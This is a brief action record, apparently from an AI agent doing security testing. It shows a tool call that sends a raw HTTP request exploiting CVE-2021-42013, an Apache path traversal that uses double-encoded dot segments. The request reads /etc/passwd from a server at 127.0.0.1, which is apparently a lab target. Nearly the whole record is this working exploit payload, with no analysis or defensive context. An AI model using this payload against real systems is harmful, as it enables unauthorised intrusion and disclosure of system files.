# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"CVE-2021-42013 双重编码穿越读 /etc/passwd","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"no","packet":"GET /.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1\r\nHost: 127.0.0.1:32935\r\nUser-Agent: curl/7.68.0\r\nAccept: */*\r\nConnection: close\r\n\r\n","timeout":10},"identifier":"traversal_double_encoded"}
```

